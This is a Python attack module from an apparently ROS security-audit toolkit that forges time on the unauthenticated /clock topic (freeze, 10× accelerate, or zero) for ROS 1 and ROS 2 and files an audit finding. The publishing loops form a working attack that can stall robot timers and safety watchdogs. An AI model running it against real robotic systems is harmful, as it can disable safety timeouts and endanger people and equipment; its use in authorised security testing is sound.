"""ros_clock_attack: manipulate the system time source by publishing to /clock.

If the target uses use_sim_time=true, ALL its nodes use the /clock topic instead of wall-clock time. Since /clock is unauthenticated, any network participant can control the entire system's time with one publication — one of the catalog's most systemic attacks for its effort.

Modes (`attack_mode`):
  - freeze      → repeatedly publish the same timestamp; timers and watchdogs freeze.
  - accelerate  → publish time at 10× real speed; security timeouts expire early.
  - zero        → publish t=0; invalidates estimates of "fresh data".

Shared module (`ROS_VERSION="any"`): registered in both workers. Select the ROS 1 (rospy) or ROS 2 (rclpy) branch through params.ros_version using lazy imports, so each worker imports only its installed stack."""
from __future__ import annotations

import json
import os
import subprocess
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    install_graceful_sigterm,
    ROS_NAME_RE,
)

_MODES = {"freeze", "accelerate", "zero"}
_PUB_HZ = 10.0


def _detect_sim_time_ros1(master_uri: str) -> bool:
    from .xmlrpc_utils import xmlrpc_proxy
    try:
        m = xmlrpc_proxy(master_uri)
        code, _, val = m.getParam("/rosario_clock", "/use_sim_time")
        return bool(val) if code == 1 else False
    except Exception:
        return False


def _detect_sim_time_ros2(domain_id: int) -> bool:
    """Best-effort: enumerates the domain nodes and queries use_sim_time on each one.
    Returns True as soon as one node has it set to true (the system uses a simulated clock)."""
    env = {**os.environ, "ROS_DOMAIN_ID": str(int(domain_id))}

    def _ros2(cmd: str, timeout: int) -> str:
        try:
            r = subprocess.run(
                ["bash", "-c", f"source /opt/ros/humble/setup.bash && {cmd}"],
                capture_output=True, text=True, timeout=timeout, env=env,
            )
            return r.stdout
        except Exception:
            return ""

    # DDS discovery in a non-standard domain (e.g. 42) may be cold in
    # a newly created subprocess → retry enumeration until nodes appear.
    nodes: list[str] = []
    for _ in range(3):
        nodes = [n.strip() for n in _ros2("ros2 node list", 8).splitlines()
                 if n.strip() and not n.startswith("WARNING")]
        if nodes:
            break
        time.sleep(2)
    for node in nodes[:40]:
        # node comes from DDS discovery, not client input — but a
        # a hostile participant could advertise a name containing shell
        # shell. Discard it BEFORE interpolating into _ros2 bash -c.
        if not ROS_NAME_RE.match(node):
            continue
        if "true" in _ros2(f"ros2 param get {node} use_sim_time", 5).lower():
            return True
    return False


class RosClockAttackModule(AttackModule):
    MODULE_NAME = "ros_clock_attack"
    ROS_VERSION = "any"
    PHASE = "exploit"
    DEFAULT_DURATION = 15
    DESCRIPTION = (
        "Publish manipulated time on /clock and query indications of use_sim_time; "
        "does not verify the effect on remote nodes. ROS 1 and 2."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["attack_mode", "duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        mode = params.attack_mode or "freeze"
        if mode not in _MODES:
            raise ValueError(f"attack_mode must be one of {sorted(_MODES)} (received: {mode!r})")
        if params.ros_version == "1" and not params.master_uri:
            raise ValueError("Required parameter 'master_uri' for ROS 1")

    def run(self, params: TargetParams) -> AuditReportSchema:
        mode = params.attack_mode or "freeze"
        duration = min(max(params.duration_seconds, 1), 120)
        self.log.info(f"clock_attack mode={mode} for {duration}s (ROS {params.ros_version})")

        if params.ros_version == "1":
            sim_time, count, subs = self._run_ros1(params, mode, duration)
        else:
            sim_time, count, subs = self._run_ros2(params, mode, duration)

        # use_sim_time=true indicates that at least one queried node may rely
        # on /clock; it does not prove all nodes do or that time changed.
        if sim_time:
            severity, confidence = Severity.HIGH, "likely"
            verdict = ("Found use_sim_time=true in the queried configuration: those nodes "
                       "may depend on /clock. No time jump or which nodes applied it was verified.")
        elif subs > 0:
            severity, confidence = Severity.HIGH, "likely"
            verdict = f"Detected {subs} subscriber(s) connected to /clock; receipt or a clock change was not verified."
        else:
            severity, confidence = Severity.LOW, "potential"
            verdict = ("Neither use_sim_time nor connected subscribers were observed; creating a local publisher "
                       "does not demonstrate that a remote node accepts /clock.")

        finding = Finding(
            title=f"/clock manipulation (mode {mode})",
            description=(
                f"Published {count} messages on /clock in '{mode}' mode without authentication. {verdict}"
            ),
            evidence=f"mode={mode} | messages={count} | subscribers={subs} | use_sim_time={sim_time}",
            severity=severity,
            confidence=confidence,
        )

        self.log.success(f"clock_attack complete: {count} msgs, subs={subs}, use_sim_time={sim_time}")
        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"/clock manipulado (modo {mode}): {count} msgs, use_sim_time={sim_time}, {subs} sub(s).",
            findings=[finding],
            raw_output=json.dumps(
                {"mode": mode, "messages": count, "subscribers": subs,
                 "use_sim_time": sim_time, "duration_seconds": duration},
                indent=2, ensure_ascii=False,
            ),
            success=True,
        )

    # ── ROS 1 (rospy) ────────────────────────────────────────────────────────
    def _run_ros1(self, params: TargetParams, mode: str, duration: int):
        import rospy
        from rosgraph_msgs.msg import Clock

        os.environ["ROS_MASTER_URI"] = params.master_uri
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        sim_time = _detect_sim_time_ros1(params.master_uri)
        rospy.init_node("rosario_clock", anonymous=True, disable_signals=True)
        install_graceful_sigterm("clock attack cancelled")
        pub = rospy.Publisher("/clock", Clock, queue_size=10)
        time.sleep(1.0)

        start = time.time()
        end = start + duration
        count, subs = 0, 0
        period = 1.0 / _PUB_HZ
        while time.time() < end and not rospy.is_shutdown():
            elapsed = time.time() - start
            msg = Clock()
            if mode == "freeze":
                msg.clock = rospy.Time.from_sec(start)
            elif mode == "zero":
                msg.clock = rospy.Time(0)
            else:  # accelerate
                msg.clock = rospy.Time.from_sec(start + elapsed * 10.0)
            pub.publish(msg)
            count += 1
            subs = max(subs, pub.get_num_connections())
            time.sleep(period)
        rospy.signal_shutdown("clock attack complete")
        return sim_time, count, subs

    # ── ROS 2 (rclpy) ────────────────────────────────────────────────────────
    def _run_ros2(self, params: TargetParams, mode: str, duration: int):
        os.environ["ROS_DOMAIN_ID"] = str(int(params.ros_domain_id))
        sim_time = _detect_sim_time_ros2(params.ros_domain_id)

        import rclpy
        from rosgraph_msgs.msg import Clock
        from builtin_interfaces.msg import Time as TimeMsg

        rclpy.init()
        node = rclpy.create_node("rosario_clock")
        pub = node.create_publisher(Clock, "/clock", 10)
        time.sleep(1.0)

        start = time.time()
        end = start + duration
        count, subs = 0, 0
        period = 1.0 / _PUB_HZ
        try:
            while time.time() < end:
                elapsed = time.time() - start
                if mode == "freeze":
                    t = start
                elif mode == "zero":
                    t = 0.0
                else:  # accelerate
                    t = start + elapsed * 10.0
                msg = Clock()
                msg.clock = TimeMsg(sec=int(t), nanosec=int((t - int(t)) * 1e9))
                pub.publish(msg)
                count += 1
                subs = max(subs, node.count_subscribers("/clock"))
                rclpy.spin_once(node, timeout_sec=0.0)
                time.sleep(period)
        finally:
            node.destroy_node()
            rclpy.shutdown()
        return sim_time, count, subs
